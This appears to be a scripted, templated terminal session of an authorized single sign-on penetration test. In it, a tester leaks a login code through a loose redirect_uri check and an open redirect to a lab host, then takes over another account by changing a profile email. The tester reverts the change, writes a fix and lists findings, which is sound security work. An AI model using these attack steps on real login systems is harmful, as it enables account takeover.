%title Single sign-on
%about testing the login of a web application, step by step
%group testing
%let idp = https://idp-test.@{dom}
%let app = https://app-test.@{dom}
%let st = hex 16
%let cid = @{project}-web
%log login test of @{app}, own test accounts, approved by @{p2}
%cd ~/work/@{org}-sso
$ mkdir -p work/@{org}-sso && cd $_
$ curl -s @{idp}/.well-known/openid-configuration | jq '{issuer, authorization_endpoint, token_endpoint, code_challenge_methods_supported, response_types_supported}'
%wait .3 .9
{
  "issuer": "@{idp}",
  "authorization_endpoint": "@{idp}/authorize",
  "token_endpoint": "@{idp}/token",
  "code_challenge_methods_supported": [
    "S256"
  ],
  "response_types_supported": [
    "code"
  ]
}
%thought modern enough. now what does the application make of it
$ curl -si @{app}/login | grep -iE '^(HTTP|location|set-cookie)'
%wait .2 .6
HTTP/2 302
location: @{idp}/authorize?response_type=code&client_id=@{cid}&redirect_uri=@{app}/callback&scope=openid+email&state=@{st}
set-cookie: pre=@{hex 24}; Path=/; HttpOnly; Secure; SameSite=Lax
%thought a state, good. no code_challenge, not good but not the end of the world. no nonce either
%vim flow.py
"""Walk through the login as a browser would, and change one thing at a time."""
import sys
import urllib.parse as up

import requests

APP, IDP = "@{app}", "@{idp}"


def login(user, change=None, callback=None):
    s = requests.Session()
    r = s.get(APP + "/login", allow_redirects=False)
    url = up.urlsplit(r.headers["location"])
    q = dict(up.parse_qsl(url.query))
    q.update(change or {})
    r = s.get(f"{IDP}/authorize", params=q)
    if r.status_code != 200:
        return "authorize", r.status_code, r.text[:60]
    r = s.post(r.url, data={"user": user, "password": open("pw").read().strip()},
               allow_redirects=False)
    back = up.urlsplit(r.headers.get("location", ""))
    c = dict(up.parse_qsl(back.query))
    c.update(callback or {})
    r = s.get(f"{back.scheme}://{back.netloc}{back.path}", params=c, allow_redirects=False)
    return back.netloc, r.status_code, r.headers.get("location", r.text[:60])


tests = {
    "normal": {},
    "other redirect host": {"change": {"redirect_uri": "https://evil.example/callback"}},
    "redirect, extra path": {"change": {"redirect_uri": APP + "/callback/../out"}},
    "redirect, subdomain": {"change": {"redirect_uri": APP.replace("app-test", "x.app-test") + "/callback"}},
    "no state": {"callback": {"state": ""}},
    "wrong state": {"callback": {"state": "0" * 16}},
}
for name, args in tests.items():
    print(f"{name:<22}", *login("tester1", **args))
%end
$ pass show @{org}/tester > pw && python3 flow.py
%wait 6 12
normal                 app-test.@{dom} 302 /home
other redirect host    authorize 400 redirect_uri not registered
@{yellow redirect, extra path   app-test.@{dom} 302 /home}
redirect, subdomain    authorize 400 redirect_uri not registered
no state               app-test.@{dom} 400 bad state
wrong state            app-test.@{dom} 400 bad state
%thought most of it is tight. but the path is compared loosely: /callback/../out passes. so the code can land on any page of the app
%thought only a problem when some page sends visitors on to somewhere else. is there one
$ curl -s @{app}/sitemap.json | jq -r '.routes[]' | grep -iE 'out|redirect|go|next|return'
/logout
/out
/invoices/checkout
$ curl -si '@{app}/out?to=https://example.org/' | grep -iE '^(HTTP|location)'
%wait .1 .4
HTTP/2 302
location: https://example.org/
%thought there it is, a page that sends you anywhere. together these two leak the login code, in the referer or in the address
$ python3 - <<'X'
%+ from flow import login
%+ print(*login("tester1", change={"redirect_uri": "@{app}/callback/../out?to=https://catch.lab.example/"}))
%+ X
%wait 1.5 3
app-test.@{dom} 302 https://catch.lab.example/?code=@{b64 30}&state=@{st}
%thought a login code of my own test account, at my own server. can it be used from there? without pkce, yes
$ curl -s @{idp}/token -d grant_type=authorization_code -d code=@{b64 30} -d client_id=@{cid} -d redirect_uri=@{app}/callback | jq -c 'keys'
%wait .2 .7
["error","error_description"]
$ «curl -s @{idp}/token -d grant_type=authorization_code -d code=@{b64 30} -d client_id=@{cid} -d redirect_uri=@{app}/callback | jq ».error_description
%wait .2 .7
"client authentication required"
%thought needs the secret of the app too. good, one lock holds. but feed the code to the app's own callback and you are in
%thought so: medium to high. next, what does the app do with the answer
$ python3 -c "
%+ import json, base64
%+ t = open('idtoken').read().split('.')
%+ for p in t[:2]: print(json.loads(base64.urlsafe_b64decode(p + '==')))"
{'alg': 'RS256', 'kid': '@{hex 8}', 'typ': 'JWT'}
{'iss': '@{idp}', 'aud': '@{cid}', 'sub': '@{uuid}', 'email': 'tester1@@{dom}', 'email_verified': False, 'exp': @{now %s}}
%thought email_verified: False. does the app look at sub or at email? change the address of tester2 and see
$ curl -s -X PATCH @{idp}/me -H "authorization: Bearer $(cat t2)" -d 'email=tester1@@{dom}' | jq -c '{email, email_verified}'
%wait .2 .7
{"email":"tester1@@{dom}","email_verified":false}
$ python3 -c "from flow import login; print(*login('tester2'))"; curl -s -b jar2 @{app}/api/me | jq -c '{name, email, invoices}'
%wait 2 4
app-test.@{dom} 302 /home
@{red}{"name":"Tester One","email":"tester1@@{dom}","invoices":12}@{off}
%thought tester2 is logged in as tester1. just by typing another address in a profile. that is the big one
%thought i could be anyone here. stop, put it back, call @{first2} now and not tomorrow
$ curl -s -X PATCH @{idp}/me -H "authorization: Bearer $(cat t2)" -d 'email=tester2@@{dom}' | jq -c .email
%wait .2 .7
"tester2@@{dom}"
$ grep -rn 'email' ~/src/app/auth/*.py | head -5
/home/@{me}/src/app/auth/callback.py:38:    user = User.by_email(claims["email"])
/home/@{me}/src/app/auth/callback.py:40:        user = User.create(email=claims["email"], name=claims["name"])
%vim proposal.diff
--- a/auth/callback.py
+++ b/auth/callback.py
@@ -34,9 +34,16 @@ def callback(request):
     claims = verify(tokens["id_token"], audience=CLIENT_ID, issuer=ISSUER)
+    if claims.get("nonce") != session.pop("nonce", None):
+        raise Denied("nonce")

-    user = User.by_email(claims["email"])
+    # an address can change hands, the pair of issuer and sub never does
+    user = User.by_identity(claims["iss"], claims["sub"])
     if user is None:
+        if not claims.get("email_verified"):
+            raise Denied("confirm your address first")
         user = User.create(email=claims["email"], name=claims["name"])
+        user.add_identity(claims["iss"], claims["sub"])
%end
%notes
CRIT  app finds the user by e-mail address, not by sub. change your address, be somebody else
MED   redirect_uri is compared loosely + open redirect at /out = leaked login code
LOW   no pkce, no nonce
OK    state, other hosts, signature, client secret
%end
$ shred -u pw t2 idtoken && ls
flow.py  jar2  notes.md  proposal.diff
%thought @{first2} switches off changing addresses tonight, fix goes out tomorrow
%shownotes
